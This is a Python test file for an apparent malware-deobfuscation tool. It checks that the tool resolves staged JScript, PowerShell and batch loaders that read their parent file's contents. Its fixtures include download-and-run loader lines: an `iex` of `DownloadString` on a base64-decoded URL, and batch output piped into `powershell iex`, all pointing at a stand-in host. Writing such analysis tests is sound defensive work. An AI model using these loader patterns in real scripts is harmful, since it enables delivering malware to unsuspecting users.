"""A stage that reads the file its arguments name: when Nested analyses it on its own, the arguments
name the sample above it (only files of the case, never this machine's)."""

from __future__ import annotations

import base64
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
from test_js_techniques import _ms  # noqa: E402

from docutracex import decrypted  # noqa: E402
from docutracex.resolve import argv, js_eval  # noqa: E402

JS = ('var a = WScript.Arguments; var fso = new ActiveXObject("Scripting.FileSystemObject");'
      'var t = fso.OpenTextFile(a(0), 1).ReadAll(); eval(t.substring(t.indexOf("/*") + 2, t.indexOf("*/")));')


def test_arguments_name_the_parent() -> None:
    tok = argv.PARENTS.set((("factura.vbs", "' x\n/*WScript.Echo(1); var u = 'http://cdn-update.example.net/f';*/"),))
    try:
        s = js_eval.resolve(JS)
    finally:
        argv.PARENTS.reset(tok)
    assert any("cdn-update.example.net" in str(x.data) for x in s.stages)


def test_without_a_parent_the_arguments_stay_unknown() -> None:
    s = js_eval.resolve(JS)
    assert not any("cdn-update" in str(x.data) for x in s.stages)
    assert argv.text_of("C:\\Windows\\win.ini") is None


def test_base64_text_of_a_pe_is_written_as_the_pe() -> None:
    pe = _ms().xworm_named_exe()
    raw, ext = decrypted._b64_file(base64.b64encode(pe))
    assert raw == pe and ext == ".exe"
    assert decrypted._b64_file(base64.b64encode(b"just some text, not a file" * 4)) is None


PARENT = "@echo off\n:: Factura 2026-0187\n::PAYLOAD:aHR0cDovL2Nkbi11cGRhdGUuZXhhbXBsZS5uZXQvZg==\n"


def _with_parent(fn):  # noqa: ANN001, ANN202
    tok = argv.PARENTS.set((("factura.bat", PARENT),))
    try:
        return fn()
    finally:
        argv.PARENTS.reset(tok)


def test_powershell_args_name_the_parent() -> None:
    from docutracex.resolve import ps_eval
    code = ("$l = (Get-Content $args[0])[2];"
            "$u = [Text.Encoding]::ASCII.GetString([Convert]::FromBase64String($l.Substring(10)));"
            "iex (\"(New-Object Net.WebClient).DownloadString('\" + $u + \"')\")")
    s = _with_parent(lambda: ps_eval.resolve(code))
    assert any("cdn-update.example.net/f" in str(x.data) for x in s.stages), s.errors
    t = _with_parent(lambda: ps_eval.resolve("iex ([IO.File]::ReadAllText($args[0]).Substring(0, 9))"))
    assert any(str(x.data) == "@echo off" for x in t.stages)


def test_batch_type_of_its_argument_piped_into_powershell() -> None:
    from docutracex.resolve import bat_eval
    parent = "@echo off\nrem 0187\nWrite-Host 'http://cdn-update.example.net/g'\n"
    child = 'type "%~1" | powershell -NoProfile -Command "$l=@($input);iex ($l[2..($l.Length-1)] -join [char]10)"\n'
    tok = argv.PARENTS.set((("factura.bat", parent),))
    try:
        s = bat_eval.resolve(child)
    finally:
        argv.PARENTS.reset(tok)
    (st,) = [x for x in s.stages if "cdn-update.example.net/g" in str(x.data)]
    assert str(st.data).startswith("Write-Host") and any("from 3 on" in r for r in st.recipe)


def test_parent_args_sample_yields_the_client() -> None:
    """The .ps1 the batch writes, analysed on its own: $args[0] is the batch, its ::P: lines the EXE."""
    from docutracex.resolve import bat_eval, ps_eval
    bat = _ms().bat_parent_args_bat().decode()
    (ps1,) = [x for x in bat_eval.resolve(bat).stages if "Get-Content $args[0]" in str(x.data)]
    code = ps1.data.decode() if isinstance(ps1.data, (bytes, bytearray)) else str(ps1.data)
    tok = argv.PARENTS.set((("factura.bat", bat),))
    try:
        s = ps_eval.resolve(code)
    finally:
        argv.PARENTS.reset(tok)
    assert any(bytes(x.data) == _ms().xworm_named_exe() for x in s.stages if isinstance(x.data, (bytes, bytearray)))
